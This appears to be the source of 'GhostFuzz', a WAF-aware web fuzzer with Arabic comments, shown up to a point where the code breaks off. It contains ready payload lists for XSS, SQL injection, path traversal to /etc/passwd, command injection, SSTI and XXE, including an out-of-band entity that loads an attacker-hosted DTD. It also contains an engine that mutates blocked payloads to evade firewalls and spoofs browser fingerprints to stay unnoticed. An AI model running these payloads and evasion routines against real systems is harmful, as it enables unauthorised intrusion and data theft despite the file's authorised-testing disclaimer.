#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
GhostFuzz v1.0 - Smart WAF-aware fuzzer for bug bounty
=======================================================
فكرة الأداة (How it works):
  1) Baseline      : قياس الاستجابة الطبيعية بقيم بريئة (a=a, hello123, ...)
  2) WAF map       : أزواج قيم (بريئة مقابل خطرة) لمعرفة ما يحظره الجدار بالضبط
                     مثال: يخبرك أن 1=1 محظور بينما a=a يمر
  3) Payloads      : فحص حِزم الثغرة المختارة (XSS / SQLi / LFI / ...) مع رصد الحجب
  4) Auto-mutation : عند حجب أي payload تُجرَّب طفرات تلقائياً
                     (ترميز مزدوج، تبديل حالة الأحرف، تعليقات SQL ...)،
                     وتتعلّم الأداة التقنية الأنجح فتستخدمها أولاً لاحقاً
  5) Findings      : رصد النتائج المثمرة (انعكاس XSS، أخطاء SQL، محتوى ملفات،
                     تحويل مفتوح، حساب SSTI، تنفيذ أوامر، تأخير زمني)

أمثلة سريعة (Quick examples):
  python3 ghostfuzz.py                                   # المعالج التفاعلي / wizard
  python3 ghostfuzz.py -u "https://site.com/?q=FUZZ" -m xss
  python3 ghostfuzz.py -l urls.txt -m sqli --stealth paranoid
  python3 ghostfuzz.py -u "https://site.com/" --data "user=FUZZ&pass=x" -m sqli
  python3 ghostfuzz.py -u "https://site.com/?q=test" --param q -m xss

تنبيه قانوني / LEGAL:
  للاستخدام على أهداف مصرح بها فقط (برامج Bug Bounty داخل النطاق المسموح).
  For authorized testing only. احترم قواعد كل برنامج وحدوده ومعدل الطلبات.
"""

import argparse
import html as html_mod
import ipaddress
import json
import os
import random
import re
import socket
import sys
import time
from collections import defaultdict
from dataclasses import dataclass, field
from urllib.parse import urlparse, parse_qsl, urlencode, quote

try:
    import requests
    import requests.exceptions
except ImportError:
    print("[!] Missing dependency 'requests'  ->  pip install requests")
    sys.exit(1)

# curl_cffi (اختياري): يمنح الأداة بصمة TLS مطابقة لمتصفح حقيقي - أقوى تمويه
try:
    from curl_cffi import requests as cffi_requests
    HAS_CFFI = True
except ImportError:
    cffi_requests = None
    HAS_CFFI = False

VERSION = "1.0"


# ---------------------------------------------------------------------------
# الالوان / Terminal colors
# ---------------------------------------------------------------------------
class Palette:
    def __init__(self, enabled=True):
        self.on = enabled

    def _c(self, code, s):
        return "\033[%sm%s\033[0m" % (code, s) if self.on else str(s)

    def red(self, s):     return self._c("31;1", s)
    def green(self, s):   return self._c("32;1", s)
    def yellow(self, s):  return self._c("33;1", s)
    def blue(self, s):    return self._c("34;1", s)
    def magenta(self, s): return self._c("35;1", s)
    def cyan(self, s):    return self._c("36;1", s)
    def dim(self, s):     return self._c("2", s)
    def bold(self, s):    return self._c("1", s)


# ---------------------------------------------------------------------------
# ملفات رأس متصفح حقيقية (ليس User-Agent فقط) - تبقى ثابتة خلال الجلسة
# ---------------------------------------------------------------------------
BROWSER_PROFILES = [
    {   # Chrome / Windows
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,"
                  "image/avif,image/webp,image/apng,*/*;q=0.8,"
                  "application/signed-exchange;v=b3;q=0.7",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
        "Sec-Ch-Ua": '"Chromium";v="131", "Not_A Brand";v="24"',
        "Sec-Ch-Ua-Mobile": "?0",
        "Sec-Ch-Ua-Platform": '"Windows"',
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-User": "?1",
        "Upgrade-Insecure-Requests": "1",
    },
    {   # Firefox / Windows
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) "
                      "Gecko/20100101 Firefox/133.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,"
                  "image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-User": "?1",
    },
    {   # Safari / macOS
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                      "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 "
                      "Safari/605.1.15",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "same-origin",
    },
]


# ---------------------------------------------------------------------------
# قاعدة الـ Payloads (مختارة بذكاء - قابلة للتوسعة بسهولة)
# ---------------------------------------------------------------------------
BENIGN_PROBES = ["a=a", "hello123", "test-value"]


def _p(payload, tags, note=""):
    return {"p": payload, "tags": tags, "note": note}


VULN_CLASSES = {
    "xss": {
        "en": "XSS (Cross-Site Scripting)",
        "ar": "حقن السكربتات عبر الموقع",
        "payloads": [
            _p("<script>alert(1)</script>", ["<script", "alert"]),
            _p("<script>confirm(1)</script>", ["<script", "confirm"]),
            _p("<script src=x></script>", ["<script", "src="]),
            _p("<img src=x onerror=alert(1)>", ["<img", "onerror", "alert"]),
            _p("<svg onload=alert(1)>", ["<svg", "onload", "alert"]),
            _p("<svg onload=confirm(1)>", ["<svg", "onload", "confirm"]),
            _p("<body onload=alert(1)>", ["<body", "onload", "alert"]),
            _p("<details open ontoggle=alert(1)>", ["ontoggle", "alert"]),
            _p("<video src=x onerror=alert(1)>", ["<video", "onerror", "alert"]),
            _p("<input onfocus=alert(1) autofocus>", ["<input", "onfocus", "alert"]),
            _p("<marquee onstart=alert(1)>", ["onstart", "alert"]),
            _p("<iframe src=javascript:alert(1)>", ["<iframe", "javascript:", "alert"]),
            _p("javascript:alert(1)", ["javascript:", "alert"]),
            _p("jaVasCript:alert(1)", ["javascript:", "alert"]),
            _p("<div onmouseover=alert(1)>hover</div>", ["onmouseover", "alert"]),
            _p('"><svg onload=alert(1)>', ["<svg", "onload", "alert", "breakout"]),
            _p("'><svg onload=alert(1)>", ["<svg", "onload", "alert", "breakout"]),
            _p("<xss id=x tabindex=1 onactivate=alert(1)>", ["onactivate", "alert"]),
            _p("<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>",
               ["<img", "onerror", "mutation-chain"]),
        ],
    },
    "sqli": {
        "en": "SQL Injection",
        "ar": "حقن SQL",
        "payloads": [
            _p("1=1", ["1=1"]),
            _p("' OR 1=1--", ["1=1", "or", "comment"]),
            _p("' OR '1'='1", ["or", "quotes"]),
            _p('" OR ""="', ["or", "quotes"]),
            _p("' OR 1=1#", ["1=1", "or"]),
            _p("admin'--", ["quotes", "comment"]),
            _p("') OR ('1'='1", ["or", "quotes"]),
            _p("-1 OR 1=1", ["1=1", "or"]),
            _p("1' ORDER BY 10--", ["order by", "comment"]),
            _p("1 UNION SELECT NULL--", ["union select"]),
            _p("' UNION SELECT NULL,NULL--", ["union select"]),
            _p("1 UNION SELECT table_name FROM information_schema.tables--",
               ["union select", "information_schema"]),
            _p("' AND SLEEP(5)--", ["sleep", "time-based"]),
            _p("1; WAITFOR DELAY '0:0:5'--", ["waitfor", "time-based"]),
            _p("1; SELECT pg_sleep(5)--", ["pg_sleep", "time-based"]),
            _p("' AND 1=CONVERT(int, 'x')--", ["convert", "error-based"]),
        ],
    },
    "lfi": {
        "en": "LFI / Path Traversal",
        "ar": "تضمين الملفات المحلية",
        "payloads": [
            _p("../../etc/passwd", ["../", "etc/passwd"]),
            _p("../../../etc/passwd", ["../", "etc/passwd"]),
            _p("....//....//etc/passwd", ["....//", "etc/passwd"]),
            _p("..%2f..%2f..%2fetc/passwd", ["..%2f", "etc/passwd"]),
            _p("..%252f..%252fetc/passwd", ["..%252f", "etc/passwd"]),
            _p("%2e%2e%2f%2e%2e%2fetc/passwd", ["%2e%2e", "etc/passwd"]),
            _p("/etc/passwd", ["etc/passwd"]),
            _p("//etc/passwd", ["etc/passwd"]),
            _p("..;/..;/etc/passwd", ["..;/", "etc/passwd"]),
            _p("php://filter/convert.base64-encode/resource=index.php", ["php://"]),
            _p("file:///etc/passwd", ["file://", "etc/passwd"]),
            _p("..\\..\\..\\windows\\win.ini", ["..\\", "win.ini"]),
            _p("....\\....\\....\\windows\\win.ini", ["....\\", "win.ini"]),
            _p("%c0%ae%c0%ae/etc/passwd", ["%c0%ae", "etc/passwd"]),
        ],
    },
    "redirect": {
        "en": "Open Redirect",
        "ar": "التحويل المفتوح",
        "payloads": [
            _p("//{RH}", ["//host"]),
            _p("https://{RH}", ["https", "host"]),
            _p("https://{RH}/", ["https", "host"]),
            _p("///{RH}", ["///"]),
            _p("https:{RH}", ["https-no-slash"]),
            _p("https://user@{RH}", ["userinfo-@"]),
            _p("https://user:pass@{RH}", ["userinfo-pass"]),
            _p("%2f%2f{RH}", ["%2f%2f"]),
            _p("https://trusted.com.{RH}", ["dot-subdomain"]),
            _p("https://trusted.com@{RH}", ["@-trick"]),
            _p("//{RH}\\", ["backslash"]),
            _p("javascript:alert(document.domain)", ["javascript:"]),
        ],
    },
    "ssti": {
        "en": "SSTI (Template Injection)",
        "ar": "حقن القوالب",
        "payloads": [
            _p("{{7*7}}", ["{{}}"]),
            _p("${7*7}", ["${}"]),
            _p("<%= 7*7 %>", ["<%%>"]),
            _p("#{7*7}", ["#{}"]),
            _p("*{7*7}", ["*{}"]),
            _p("{{7*'7'}}", ["{{}}", "jinja"]),
            _p("${{7*7}}", ["${{}}"]),
            _p("#set($x=7*7)${x}", ["velocity"]),
            _p("{{constructor.constructor('return 1')()}}", ["constructor"]),
            _p("${T(java.lang.Runtime).getRuntime()}", ["java-runtime"]),
            _p("{{ ''.__class__.__mro__ }}", ["python-mro"]),
            _p("<%= `id` %>", ["erb-backtick"]),
        ],
    },
    "cmdi": {
        "en": "Command Injection",
        "ar": "حقن الأوامر",
        "payloads": [
            _p(";id", [";"]),
            _p("|id", ["|"]),
            _p("&&id", ["&&"]),
            _p("&id", ["&"]),
            _p("||id", ["||"]),
            _p("`id`", ["backtick"]),
            _p("$(id)", ["$()"]),
            _p(";id;", [";"]),
            _p("%0aid", ["%0a"]),
            _p(";cat${IFS}/etc/passwd", ["${IFS}"]),
            _p("$(cat /etc/passwd)", ["$()", "etc/passwd"]),
            _p("| id", ["|", "space"]),
        ],
    },
    "xxe": {
        "en": "XXE (XML External Entity)",
        "ar": "كيانات XML الخارجية",
        "payloads": [
            _p('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe "test">]>'
               '<root>&xxe;</root>', ["<!ENTITY", "&xxe;"]),
            _p('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '
               '"file:///etc/passwd">]><root>&xxe;</root>', ["<!ENTITY", "file://"]),
            _p('<!DOCTYPE r [<!ENTITY % sp SYSTEM "http://{RH}/x.dtd"> %sp;]>',
               ["parameter-entity", "oob"]),
            _p('<root xmlns:xi="http://www.w3.org/2001/XInclude">'
               '<xi:include href="file:///etc/passwd"/></root>', ["xinclude", "file://"]),
            _p('<?xml version="1.0"?><!DOCTYPE data [<!ENTITY dtd SYSTEM '
               '"http://{RH}/evil.dtd">]><data>&dtd;</data>', ["system", "oob"]),
            _p('<svg xmlns="http://www.w3.org/2000/svg">'
               '<script>alert(1)</script></svg>', ["svg-xss"]),
        ],
    },
}

MODE_KEYS = list(VULN_CLASSES.keys()) + ["wafmap", "custom"]


# ---------------------------------------------------------------------------
# أزواج فحص الـ WAF: القيمة الخطرة فقط (القيم البريئة تغطيها الـ baseline)
# (value, label, related classes)
# ---------------------------------------------------------------------------
PAIRS = [
    ("1=1",                        "SQL numeric equality",   ("sqli",)),
    ("' OR '1'='1",                "SQL string OR",          ("sqli",)),
    ("UNION SELECT",               "SQL union",              ("sqli",)),
    ("SELECT * FROM x",            "SQL select",             ("sqli",)),
    ("<script>alert(1)</script>",  "script tag + alert",     ("xss",)),
    ("<script src=x></script>",    "script tag only",        ("xss",)),
    ("<svg>",                      "svg tag only",           ("xss",)),
    ("<img>",                      "img tag only",           ("xss",)),
    ("<iframe>",                   "iframe tag only",        ("xss",)),
    ("alert(1)",                   "alert call only",        ("xss",)),
    ("confirm(1)",                 "confirm call only",      ("xss",)),
    ("onerror=alert(1)",           "event handler",          ("xss",)),
    ("onload=alert(1)",            "onload handler",         ("xss",)),
    ("javascript:alert(1)",        "js protocol",            ("xss", "redirect")),
    ("<ScRiPt>",                   "mixed-case script",      ("xss",)),
    ("%3Cscript%3E",               "url-encoded script",     ("xss",)),
    ("eval(atob('MTIz'))",         "eval base64",            ("xss",)),
    ("document.cookie",            "DOM cookie access",      ("xss",)),
    ("../../etc/passwd",           "path traversal",         ("lfi",)),
    ("etc/passwd",                 "unix file path",         ("lfi",)),
    ("windows/win.ini",            "windows file path",      ("lfi",)),
    ("php://input",                "php stream wrapper",     ("lfi",)),
    ("{{7*7}}",                    "template expression",    ("ssti",)),
    ("$(id)",                      "command substitution",   ("cmdi",)),
    ("`id`",                       "backtick execution",     ("cmdi",)),
    (";id",                        "semicolon execution",    ("cmdi",)),
    ("<!ENTITY xxe SYSTEM",        "XXE entity",             ("xxe",)),
]


# ---------------------------------------------------------------------------
# مستويات التخفي / stealth levels (ثوان بين الطلبات)
# ---------------------------------------------------------------------------
STEALTH_LEVELS = {
    "balanced":  (2.0, 6.0),     # متوازن - افتراضي
    "paranoid":  (8.0, 22.0),    # شبه غير مرئي
    "fast":      (0.4, 1.5),     # للاختبار المحلي فقط
}

BLOCK_CODES = {403, 406, 418, 429, 444, 499, 501, 999}

CHALLENGE_RE = re.compile(
    r"(captcha|challenge|just a moment|checking your browser|attention required"
    r"|verify (that )?you are human|pardon our interruption|ddos protection"
    r"|cf-browser-verification|ray id)", re.I)

BLOCK_BODY_RE = re.compile(
    r"(you have been blocked|blocked by|web application firewall|firewall"
    r"|security rule|access denied|request rejected|request blocked"
    r"|not acceptable|blocked due to|security scan detected)", re.I)

SQL_ERR_RE = re.compile(
    r"(sql syntax|mysql_fetch|you have an error in your sql|warning\?: mysql"
    r"|ora-\d{4,}|postgresql|sqlite_|\.jdbc|odbc driver|unclosed quotation"
    r"|quoted string not properly terminated|unterminated string)", re.I)

LFI_HIT_RE = re.compile(r"(root:x:0:0:|\[fonts\]|\[extensions\]|for 16-bit app support)", re.I)

CMDI_HIT_RE = re.compile(r"uid=\d+\([a-z_-]+\) gid=\d+", re.I)


# ---------------------------------------------------------------------------
# استجابة موحدة مهما كان الناقل (requests أو curl_cffi)
# ---------------------------------------------------------------------------
@dataclass
class Resp:
    ok: bool = False
    status: int = 0
    length: int = 0
    elapsed: float = 0.0
    body: str = ""
    headers: dict = field(default_factory=dict)
    location: str = ""
    err: str = ""


class Baseline:
    """الاستجابة الطبيعية للموقع مقابل القيم البريئة."""

    def __init__(self, resps):
        ok = [r for r in resps if r.ok]
        self.reachable = len(ok) >= 2
        self.blocked_benign = len([r for r in ok if r.status in BLOCK_CODES]) >= 2
        if ok:
            self.status = max(set(r.status for r in ok), key=[r.status for r in ok].count)
            lens = sorted(r.length for r in ok)
            self.length = lens[len(lens) // 2]
            self.body = ok[0].body
            self.elapsed = sorted(r.elapsed for r in ok)[len(ok) // 2]
        else:
            self.status, self.length, self.body, self.elapsed = 0, 0, "", 0.0


def classify(resp, base):
    """تصنيف الاستجابة: هل مرت القيمة أم حظرها الجدار؟"""
    if not resp.ok:
        return "TIMEOUT" if resp.err == "timeout" else "RESET"
    if resp.status in BLOCK_CODES:
        return "BLOCKED"
    low = resp.body.lower()
    if CHALLENGE_RE.search(low):
        return "CHALLENGE"
    similar_len = abs(resp.length - base.length) <= max(220, 0.25 * base.length)
    similar_status = resp.status == base.status
    if resp.body == base.body:
        return "ALLOWED"
    if BLOCK_BODY_RE.search(low) and not (similar_status and similar_len):
        return "BLOCKED"
    if similar_status and similar_len:
        return "ALLOWED"
    if resp.status >= 500:
        return "ERROR"
    return "MODIFIED"


def detect_hits(mode, value, resp, base, redirect_host):
    """رصد النتائج المثمرة - أهم جزء ذكي في الأداة."""
    hits = []
    if not resp.ok:
        return hits
    body = resp.body
    low = body.lower()
    if mode in ("xss", "custom") and len(value) > 4 and value.lower() in low:
        hits.append("Reflected-XSS signal: payload appears unescaped in the response")
    if SQL_ERR_RE.search(body):
        hits.append("SQL error disclosed in response (verify manually)")
    if LFI_HIT_RE.search(body):
        hits.append("Local file content detected (passwd/win.ini signature)")
    if CMDI_HIT_RE.search(body):
        hits.append("Command execution output detected (uid=...)")
    if mode == "redirect":
        loc = (resp.location or "").lower()
        if redirect_host.lower() in loc:
            hits.append("Open redirect: 3xx Location -> %s" % resp.location)
    if mode == "ssti":
        if "49" in body and "49" not in base.body:
            hits.append("SSTI signal: 7*7 evaluated to 49")
        if "7777777" in body:
            hits.append("SSTI signal: 7*'7' evaluated (template engine active)")
    if resp.elapsed >= 4.5 and (resp.elapsed - base.elapsed) >= 4.0:
        if re.search(r"(sleep|waitfor|pg_sleep|delay)", value, re.I):
            hits.append("Time-based signal: response took %.1fs (baseline %.1fs)"
                        % (resp.elapsed, base.elapsed))
    return hits


# ---------------------------------------------------------------------------
# محرك الطفرات + التعلّم
# ---------------------------------------------------------------------------
def _swap_case(s):
    return "".join(ch.upper() if random.random() < 0.5 else ch.lower() for ch in s)


def _fullwidth(s):
    # الأحرف كاملة العرض: ＜script＞ - بعض الـ WAFs تفوّتها والباك يطبّعها
    return "".join(chr(ord(ch) + 0xFEE0) if 0x21 <= ord(ch) <= 0x7E else ch for ch in s)


def _html_entity(s):
    return html_mod.escape(s, quote=True)


def _unicode_escape(s):
    return "".join(("\\u%04x" % ord(ch)) if ord(ch) > 32 and not ch.isalnum() else ch
                   for ch in s)


# (name, applicable modes, func)
MUTATION_TECHS = [
    ("case-swap",     ("all",),                           _swap_case),
    ("url-encode",    ("all",),                           lambda s: quote(s, safe="")),
    ("double-encode", ("all",),                           lambda s: quote(quote(s, safe=""), safe="")),
    ("sql-comment",   ("sqli", "ssti"),                   lambda s: s.replace(" ", "/**/")),
    ("space-to-tab",  ("sqli", "cmdi", "xss", "custom"),  lambda s: s.replace(" ", "%09")),
    ("space-to-newline", ("sqli", "cmdi"),                lambda s: s.replace(" ", "%0a")),
    ("null-byte",     ("lfi", "xss", "sqli"),             lambda s: s + "%00"),
    ("html-entity",   ("xss", "custom"),                  _html_entity),
    ("fullwidth",     ("all",),                           _fullwidth),
    ("unicode-esc",   ("xss", "custom"),                  _unicode_escape),
]
MUT_FN = {name: fn for name, cls, fn in MUTATION_TECHS}


class MutationLearner:
    """يتذكر أي تقنية طفرة تجاوزت الجدار ويقدّمها على البقية."""

    def __init__(self):
        self.tried = defaultdict(int)
        self.passed = defaultdict(int)

    def record(self, tech, ok):
        self.tried[tech] += 1
        if ok:
            self.passed[tech] += 1

    def order(self, techs):
        def rank(t):
            if self.tried[t] == 0:
                return (1, 0.0, t)
            rate = self.passed[t] / self.tried[t]
            return (0 if rate > 0 else 2, -rate, t)
        return sorted(techs, key=rank)

    def stats(self):
        return {t: {"tried": self.tried[t], "passed": self.passed[t]}
                for t in self.tried}


# ---------------------------------------------------------------------------
# الجلسة المتخفية: ترويسات متصفح كاملة + تأخير بشري + تراجع عند الحظر
# ---------------------------------------------------------------------------
class StealthSession:
    def __init__(self, opts, origin):
        self.opts = opts
        self.delay = tuple(opts.delay_range)
        self.backoff = 1.0
        self.fail_streak = 0
        self.ban_warned = False
        self.banned = False
        self.total_requests = 0
        if opts.impersonate and HAS_CFFI:
            self.sess = cffi_requests.Session(impersonate="chrome")
            self.transport = "curl-cffi (chrome TLS)"
        else:
            self.sess = requests.Session()
            self.transport = "python-requests"
        self.headers = dict(random.choice(BROWSER_PROFILES))
        if origin:
            self.headers["Referer"] = origin + "/"
        self.sess.headers.update(self.headers)
        if opts.cookies:
            for pair in opts.cookies.split(";"):
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    self.sess.cookies.set(k.strip(), v.strip())
        if opts.proxy:
            self.sess.proxies = {"http": opts.proxy, "https": opts.proxy}
        self.verify = not opts.insecure

    def sleep(self):
        lo, hi = self.delay
        d = random.uniform(lo, hi) * self.backoff
        if random.random() < 0.08:          # توقف بشري أطول بين حين وآخر
            d *= random.uniform(2.0, 4.0)
        time.sleep(d)

    def _track_fail(self):
        self.fail_streak += 1
        if self.fail_streak == 4 and not self.ban_warned:
            self.ban_warned = True
            self.backoff = 2.5
            print("      [!] 4 consecutive failures - possible rate-limit/ban."
                  " Slowing down 2.5x ...") 
        if self.fail_streak >= 8:
            self.banned = True

    def request(self, method, url, data=None, extra_headers=None):
        self.sleep()
        self.total_requests += 1
        hdrs = dict(extra_headers) if extra_headers else None
        t0 = time.monotonic()
        try:
            r = self.sess.request(method, url, data=data, headers=hdrs,
                                  timeout=self.opts.timeout,
                                  allow_redirects=False, verify=self.verify)
        except Exception as e:
            s = str(e).lower()
            if "timeout" in s or "timed out" in s:
                err = "timeout"
            elif "reset" in s or "refused" in s or "connection" in s or "ssl" in s:
                err = "reset"
            else:
                err = type(e).__name__
            self._track_fail()
            return Resp(ok=False, err=err)
        elapsed = time.monotonic() - t0
        self.fail_streak = 0
        try:
            body = r.text or ""
        except Exception:
            body = ""
        try:
            headers = {k.lower(): v for k, v in r.headers.items()}
        except Exception:
            headers = {}
        return Resp(ok=True, status=r.status_code, length=len(body), elapsed=elapsed,
                    body=body[:40000], headers=headers,
                    location=headers.get("location", ""))


# ---------------------------------------------------------------------------
# الهدف: قالب طلب يحتوي FUZZ في الرابط أو الجسم أو الترويسات
# ---------------------------------------------------------------------------
# ترميز شبيه بالمتصفح: نُبقي %XX الموجودة مسبقاً والرموز الشائعة كما هي
URLSAFE = "/%+'()!*=;:,@$"


@dataclass
class Target:
    url_t: str
    mode: str = "xss"
    data_t: str = ""
    json_mode: bool = False
    header_ts: dict = field(default_factory=dict)
    method: str = "GET"

    def build(self, payload):
        url = self.url_t.replace("FUZZ", quote(payload, safe=URLSAFE))
        data = None
        if self.data_t:
            if self.json_mode:
                data = self.data_t.replace("FUZZ", json.dumps(payload)[1:-1])
            else:
                data = self.data_t.replace("FUZZ", quote(payload, safe=URLSAFE))
        headers = {k: v.replace("FUZZ", payload) for k, v in self.header_ts.items()}
        if data is not None and not any(k.lower() == "content-type" for k in headers):
            headers["Content-Type"] = ("application/json" if self.json_mode
                                       else "application/x-www-form-urlencoded")
        return url, data, headers


@dataclass
class ProbeResult:
    kind: str            # baseline | pair | payload | mutation
    value: str
    label: str = ""
    verdict: str = ""
    status: int = 0
    length: int = 0
    elapsed: float = 0.0
    hits: list = field(default_factory=list)
    tags: list = field(default_factory=list)
    mutation: str = ""
    parent: str = ""
    resp: Resp = field(default_factory=Resp)


def origin_of(url):
    p = urlparse(url)
    return "%s://%s" % (p.scheme, p.netloc) if p.scheme and p.netloc else ""


def trunc(s, n=48):
    s = s.replace("\n", " ").replace("\r", " ")
    return s if len(s) <= n else s[: n - 3] + "..."


# ---------------------------------------------------------------------------
# المحرك
# ---------------------------------------------------------------------------
class Engine:
    def __init__(self, opts, targets):
        self.opts = opts
        self.targets = targets
        self.col = Palette(enabled=not opts.no_color)
        self.results = []
        self.reports = []
        self.learner = MutationLearner()
        self.req_count = 0
        self.mut_budget = 60
        self.budget_warned = False

    # ------------------------------ helpers ------------------------------
    def _print_line(self, pr, prefix=""):
        col = self.col
        style = {
            "ALLOWED":   ("green",   "+"),
            "BLOCKED":   ("red",     "-"),
            "CHALLENGE": ("yellow",  "~"),
            "MODIFIED":  ("blue",    "m"),
            "ERROR":     ("magenta", "!"),
            "TIMEOUT":   ("cyan",    "t"),
            "RESET":     ("cyan",    "r"),
        }.get(pr.verdict, ("dim", "?"))
        color = getattr(col, style[0])
        st = str(pr.status) if (pr.status or pr.verdict not in ("TIMEOUT", "RESET")) else "ERR"
        print("  %s%s %-9s %4s %6dB %5.1fs  %s" % (
            prefix, style[1], color(pr.verdict), st, pr.length, pr.elapsed,
            trunc(pr.value)))
        for h in pr.hits:
            print("        %s [!!] %s" % (col.magenta(">>>"), h))

    def probe(self, sess, t, value, kind, label="", tags=None, base=None,
              progress=None, parent="", mutation=""):
        url, data, headers = t.build(value)
        self.req_count += 1
        resp = sess.request(t.method, url, data=data, extra_headers=headers)
        if base is not None:
            verdict = classify(resp, base)
            hits = detect_hits(t.mode, value, resp, base, self.opts.redirect_host) \
                if resp.ok else []
        else:
            verdict = "ALLOWED" if resp.ok else ("TIMEOUT" if resp.err == "timeout" else "RESET")
            hits = []
        pr = ProbeResult(kind=kind, value=value, label=label, verdict=verdict,
                         status=resp.status, length=resp.length, elapsed=resp.elapsed,
                         hits=hits, tags=list(tags or []), mutation=mutation,
                         parent=parent, resp=resp)
        self.results.append(pr)
        if progress:
            i, n = progress
            self._print_line(pr, prefix="[%3d/%d] " % (i, n))
        elif kind == "mutation":
            self._print_line(pr, prefix="   [mut] ")
        return pr

    def select_pairs(self, mode):
        if mode == "wafmap":
            return list(PAIRS)
        own = [p for p in PAIRS if mode in p[2]]
        others = [p for p in PAIRS if mode not in p[2]]
        pick = own[:4] + random.sample(others, min(4, len(others)))
        random.shuffle(pick)
        return pick

    def load_payloads(self, t):
        if t.mode == "custom":
            out = []
            try:
                with open(self.opts.payload_file, encoding="utf-8") as f:
                    for line in f:
                        line = line.strip()
                        if line and not line.startswith("#"):
                            out.append({"p": line.replace("{RH}", self.opts.redirect_host),
                                        "tags": self._auto_tokens(line), "note": ""})
            except OSError as e:
                print(self.col.red("  [!] Cannot read payload file: %s" % e))
            return out
        cls = VULN_CLASSES[t.mode]
        return [{"p": pd["p"].replace("{RH}", self.opts.redirect_host),
                 "tags": pd["tags"], "note": pd["note"]} for pd in cls["payloads"]]

    @staticmethod
    def _auto_tokens(s):
        # وسم HTML مع القوس + كلمات/مقارنات مهمة (بنفس أسلوب وسوم payloads)
        tags = re.findall(r"<[a-zA-Z][\w-]*", s)
        words = [w.lower() for w in re.findall(r"[\w:.=']{3,}", s)
                 if ("<" + w.lower()) not in [t.lower() for t in tags]]
        uniq, seen = [], set()
        for t in tags + words:
            if t not in seen:
                seen.add(t)
                uniq.append(t)
        return sorted(uniq, key=len, reverse=True)[:4]

    def estimate(self, t, pairs):
        n = 1 + len(BENIGN_PROBES) + len(pairs)
        if t.mode != "wafmap":
            np_ = len(self.load_payloads(t))
            n += np_ + min(self.mut_budget, int(np_ * 0.6) * self.opts.mutate // 2)
        return n

    def over_budget(self):
        if self.req_count >= self.opts.max_requests and not self.budget_warned:
            self.budget_warned = True
            print(self.col.yellow(
                "\n  [!] Request budget reached (%d) - stopping this target."
                % self.opts.max_requests))
        return self.req_count >= self.opts.max_requests

    # ------------------------------ main flow ------------------------------
    def run(self):
        for t in self.targets:
            try:
                self.run_target(t)
            except KeyboardInterrupt:
                print("\n  [!] Interrupted (Ctrl+C) - partial summary below.")
                self.summary(t)
                return
        print(self.col.bold("\n[*] All targets done. happy hunting!"))
        self._maybe_save_json()

    def run_target(self, t):
        col = self.col
        self.results = []
        self.req_count = 0
        self.mut_budget = 60
        self.budget_warned = False
        pairs = self.select_pairs(t.mode)
        est = self.estimate(t, pairs)
        avg = sum(self.opts.delay_range) / 2.0 + 0.8
        eta = max(1, int(est * avg / 60))
        print("\n" + col.bold("[*] Target: ") + t.url_t)
        print(col.dim("    mode=%s  stealth=%s  transport=%s  mutate=%d" %
                      (t.mode, self.opts.stealth, "curl-cffi" if
                       (self.opts.impersonate and HAS_CFFI) else "requests",
                       self.opts.mutate)))
        print(col.dim("    estimated ~%d requests, ~%d min" % (est, eta)))

        sess = StealthSession(self.opts, origin_of(t.url_t))
        if self.opts.impersonate and not HAS_CFFI:
            print(col.yellow("    [!] --impersonate needs: pip install curl_cffi"
                             " (falling back to python-requests)"))

        # 0) تسخين: طلب واحد للصفحة الرئيسة (يشبه دخول متصفح حقيقي ويلتقط الكوكيز)
        origin = origin_of(t.url_t)
        warm = sess.request("GET", origin) if origin else None
        if not (warm and warm.ok):
            print(col.red("  [!] Origin unreachable (%s) - skipping this target."
                          % (getattr(warm, "err", "") or "no response")))
            return

        # 1) الـ baseline بقيم بريئة
        base_prs = [self.probe(sess, t, v, kind="baseline")
                    for v in BENIGN_PROBES]
        base = Baseline([pr.resp for pr in base_prs])
        if not base.reachable:
            print(col.red("  [!] Baseline failed - target may be down or banning us."
                          " Skipping."))
            return
        print("  %s %s / %dB / %.1fs  (benign: %s)" % (
            col.bold("[.] Baseline:"),
            base.status, int(base.length), base.elapsed,
            col.green("ALLOWED") if not base.blocked_benign
            else col.yellow("benign values BLOCKED!")))
        if base.blocked_benign:
            print(col.yellow("      [i] WAF blocks even benign values - endpoint may"
                             " be protected aggressively or broken. Results unreliable."))

        # 2) خريطة الـ WAF (القيم الخطرة فقط - البريئة محسوبة في baseline)
        print(col.bold("  [.] WAF mapping: %d probes" % len(pairs)))
        idx = 4  # 1 warmup + 3 benign
        for pv, plabel, _cls in pairs:
            idx += 1
            self.probe(sess, t, pv, kind="pair", label=plabel,
                       tags=self._auto_tokens(pv) + [plabel],
                       base=base, progress=(idx, est))
            if sess.banned or self.over_budget():
                break
        if sess.banned:
            print(col.red("  [!] Connection failures persist - our IP may be banned."
                          " Stopping. Try later, slower stealth, or another IP."))
            self.summary(t, base)
            return

        # 3) الـ payloads الرئيسية + الطفرات الذكية
        if t.mode != "wafmap" and not self.over_budget():
